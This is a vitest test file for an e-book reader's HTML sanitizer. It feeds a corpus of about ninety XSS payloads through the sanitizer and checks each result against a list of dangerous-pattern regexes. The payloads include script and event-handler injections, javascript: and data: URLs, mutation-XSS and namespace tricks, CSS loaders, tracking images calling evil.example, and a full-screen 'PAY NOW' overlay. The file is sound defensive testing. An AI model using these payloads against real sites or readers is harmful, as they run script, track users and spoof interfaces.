import { describe, expect, it } from 'vitest';
import { sanitizeChapterHtml, sanitizePlainTextOnly } from '../lib/epub';

// A standard-style XSS corpus (OWASP cheat-sheet shapes, mXSS and namespace-confusion cases, URL-scheme obfuscation, CSS vectors, SVG/MathML, DOM
// clobbering, UI redress) run through the chapter sanitizer. Whatever survives must be inert: nothing that runs, loads, navigates, or covers the UI.
const VECTORS: Array<[string, string]> = [
  ['script tag', '<script>alert(1)</script>'],
  ['script with src', '<script src="//evil.example/x.js"></script>'],
  ['img onerror', '<img src=x onerror=alert(1)>'],
  ['img onerror quoted newline', '<img src="x"\nonerror\n=\nalert(1)>'],
  ['svg onload', '<svg onload=alert(1)>'],
  ['svg with script', '<svg><script>alert(1)</script></svg>'],
  ['svg animate href', '<svg><a><animate attributeName=href values=javascript:alert(1) /><text>x</text></a></svg>'],
  ['svg use data', '<svg><use href="data:image/svg+xml,<svg id=x xmlns=http://www.w3.org/2000/svg><image href=1 onerror=alert(1) /></svg>#x" /></svg>'],
  ['svg foreignObject', '<svg><foreignObject><iframe src="javascript:alert(1)"></iframe></foreignObject></svg>'],
  ['math mglyph mXSS', '<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>'],
  ['math maction', '<math><maction actiontype="statusline#http://evil.example" xlink:href="javascript:alert(1)">click</maction></math>'],
  ['noscript breakout', '<noscript><p title="</noscript><img src=x onerror=alert(1)>">'],
  ['style breakout', '<svg></p><style><a id="</style><img src=1 onerror=alert(1)>">'],
  ['comment breakout', '<!--><img src=x onerror=alert(1)>-->'],
  ['comment with closing trick', '<!--- ><img src=x onerror=alert(1)> -->'],
  ['cdata', '<![CDATA[<img src=x onerror=alert(1)>]]>'],
  ['iframe', '<iframe src="javascript:alert(1)"></iframe>'],
  ['iframe srcdoc', '<iframe srcdoc="<script>alert(1)</script>"></iframe>'],
  ['object data', '<object data="javascript:alert(1)"></object>'],
  ['embed', '<embed src="javascript:alert(1)">'],
  ['applet', '<applet code="x"></applet>'],
  ['form action', '<form action="javascript:alert(1)"><input type=submit></form>'],
  ['form formaction button', '<form><button formaction="javascript:alert(1)">x</button></form>'],
  ['input autofocus onfocus', '<input autofocus onfocus=alert(1)>'],
  ['textarea', '<textarea autofocus onfocus=alert(1)></textarea>'],
  ['select', '<select autofocus onfocus=alert(1)></select>'],
  ['details ontoggle', '<details open ontoggle=alert(1)>x</details>'],
  ['marquee onstart', '<marquee onstart=alert(1)>x</marquee>'],
  ['body onload', '<body onload=alert(1)>'],
  ['video source onerror', '<video><source onerror=alert(1)></video>'],
  ['audio src', '<audio src=x onerror=alert(1)></audio>'],
  ['link stylesheet', '<link rel=stylesheet href="http://evil.example/x.css">'],
  ['style import', '<style>@import "http://evil.example/x.css";</style>'],
  ['style tag', '<style>body{background:url(http://evil.example/x)}</style>'],
  ['meta refresh', '<meta http-equiv="refresh" content="0;url=http://evil.example">'],
  ['base href', '<base href="http://evil.example/"><img src=x>'],
  ['a javascript', '<a href="javascript:alert(1)">x</a>'],
  ['a javascript tab', '<a href="jav&#x09;ascript:alert(1)">x</a>'],
  ['a javascript newline', '<a href="jav&#x0A;ascript:alert(1)">x</a>'],
  ['a javascript leading space', '<a href=" \tjavascript:alert(1)">x</a>'],
  ['a javascript entity', '<a href="&#106;avascript:alert(1)">x</a>'],
  ['a data html', '<a href="data:text/html,<script>alert(1)</script>">x</a>'],
  ['a vbscript', '<a href="vbscript:msgbox(1)">x</a>'],
  ['a http external', '<a href="http://evil.example/">x</a>'],
  ['a ping', '<a href="#" ping="http://evil.example/p">x</a>'],
  ['a target blank', '<a href="http://evil.example/" target="_blank">x</a>'],
  ['img src http', '<img src="http://evil.example/track.png">'],
  ['img src protocol-relative', '<img src="//evil.example/track.png">'],
  ['img srcset', '<img srcset="http://evil.example/a.png 1x" src=x>'],
  ['img data svg', '<img src="data:image/svg+xml,<svg xmlns=http://www.w3.org/2000/svg onload=alert(1)>">'],
  ['img data html', '<img src="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">'],
  ['img blob forged', '<img src="blob:http://evil.example/00000000-0000-0000-0000-000000000000">'],
  ['img blob same origin forged', '<img src="blob:http://localhost/00000000-0000-0000-0000-000000000000">'],
  ['img file', '<img src="file:///data/data/com.vach.reader/shared_prefs/x.xml">'],
  ['img content', '<img src="content://com.android.externalstorage.documents/x">'],
  ['img longdesc / lowsrc / dynsrc', '<img src=x lowsrc="javascript:alert(1)" dynsrc="javascript:alert(1)" longdesc="http://evil.example">'],
  ['style expression', '<p style="width:expression(alert(1))">x</p>'],
  ['style url', '<p style="background:url(http://evil.example/x)">x</p>'],
  ['style url image-set', '<p style="background-image:image-set(url(http://evil.example/x) 1x)">x</p>'],
  ['style moz-binding', '<p style="-moz-binding:url(http://evil.example/x.xml#x)">x</p>'],
  ['style behavior', '<p style="behavior:url(x.htc)">x</p>'],
  ['style position fixed overlay', '<p style="position:fixed;top:0;left:0;width:100vw;height:100vh;z-index:99999;background:#fff">PAY NOW</p>'],
  ['style margin big negative', '<p style="margin-top:-99999px">x</p>'],
  ['style font-size huge', '<p style="font-size:9999px">x</p>'],
  ['style content', '<p style="content:url(http://evil.example)">x</p>'],
  ['style var', '<p style="color:var(--x)">x</p>'],
  ['style unicode escape', '<p style="b\\61ckground:u\\72l(http://evil.example)">x</p>'],
  ['style comment trick', '<p style="width:10px/**/;background:url(//evil.example)">x</p>'],
  ['id clobbering', '<img id="location" name="location"><a id="documentElement"></a><form id="body"></form>'],
  ['class and id', '<p id="root" class="reader-header">x</p>'],
  ['data attribute', '<p data-vach-anchor="x" data-evil="1" data-vach-link="javascript:alert(1)">x</p>'],
  ['on handlers uppercase', '<IMG SRC=x ONERROR=alert(1)>'],
  ['null byte tag', '<scr\u0000ipt>alert(1)</scr\u0000ipt>'],
  ['tag split', '<scr<script>ipt>alert(1)</scr</script>ipt>'],
  ['double encoded', '&lt;script&gt;alert(1)&lt;/script&gt;'],
  ['xmp / plaintext / listing', '<xmp><script>alert(1)</script></xmp><plaintext><script>alert(1)</script>'],
  ['template', '<template><script>alert(1)</script></template>'],
  ['slot / shadowroot', '<div><template shadowrootmode="open"><script>alert(1)</script></template></div>'],
  ['table background', '<table background="javascript:alert(1)"><tr><td>x</td></tr></table>'],
  ['td onclick', '<table><tr><td onclick="alert(1)">x</td></tr></table>'],
  ['ruby onclick', '<ruby onclick=alert(1)>x<rt>y</rt></ruby>'],
  ['bgsound / isindex / keygen', '<bgsound src="javascript:alert(1)"><isindex action="javascript:alert(1)"><keygen autofocus onfocus=alert(1)>'],
  ['dialog / popover', '<dialog open onclose=alert(1)>x</dialog><button popovertarget=x>b</button><div id=x popover onbeforetoggle=alert(1)>y</div>'],
  ['xlink on img', '<img xlink:href="javascript:alert(1)" src=x>'],
  ['unicode rtl override in text', '<p>‮txt.exe</p>'],
  ['huge attribute', `<p title="${'a'.repeat(100000)}">x</p>`],
  ['unclosed everything', '<p><b><i><u><div><span><table><tr><td><ul><li>'],
  ['nested tables mXSS', '<table><caption><form><table><caption></form><img src=x onerror=alert(1)>'],
  ['select mXSS', '<select><template><style></select><img src onerror=alert(1)>'],
];

const DANGEROUS = [
  /<script/i, /<iframe/i, /<object/i, /<embed/i, /<form/i, /<input/i, /<meta/i, /<link/i, /<base/i, /<style/i, /<svg/i, /<math/i, /<template/i,
  /\bon[a-z]+\s*=/i, /javascript:/i, /vbscript:/i, /data:text/i, /expression\s*\(/i, /url\s*\(/i, /@import/i, /position\s*:/i, /\shref\s*=/i, /\ssrcset\s*=/i,
  /\sping\s*=/i, /\ssrcdoc\s*=/i, /\sformaction/i, /\sid\s*=/i, /\sclass\s*=/i, /\sname\s*=/i, /http:\/\/evil/i, /\/\/evil/i,
];

async function run(markup: string) {
  const noImages = async () => null;
  const noInline = () => ({ url: 'blob:http://localhost/never' });
  return sanitizeChapterHtml(`<?xml version="1.0"?><html xmlns="http://www.w3.org/1999/xhtml"><body>${markup}</body></html>`, '', noImages, noInline);
}

describe('XSS corpus through the chapter sanitizer', () => {
  for (const [name, markup] of VECTORS) {
    it(name, async () => {
      const html = await run(markup);
      for (const pattern of DANGEROUS) expect(html, `${pattern} survived in: ${html.slice(0, 200)}`).not.toMatch(pattern);
      // and re-parsed as a document it has no element that runs or loads anything
      const doc = new DOMParser().parseFromString(html, 'text/html');
      for (const el of Array.from(doc.querySelectorAll('*'))) {
        for (const attr of Array.from(el.attributes)) {
          expect(attr.name.startsWith('on'), `${el.tagName}[${attr.name}]`).toBe(false);
          if (attr.name === 'src') expect(el.tagName).toBe('IMG'); // and its value is checked below
        }
      }
      for (const img of Array.from(doc.querySelectorAll('img[src]'))) expect(img.getAttribute('src')).toMatch(/^blob:/);
    });
  }

  it('the plain-text sanitizer used for PDF pages also drops everything', () => {
    for (const [, markup] of VECTORS) {
      const html = sanitizePlainTextOnly(markup);
      for (const pattern of DANGEROUS) expect(html).not.toMatch(pattern);
    }
  });
});
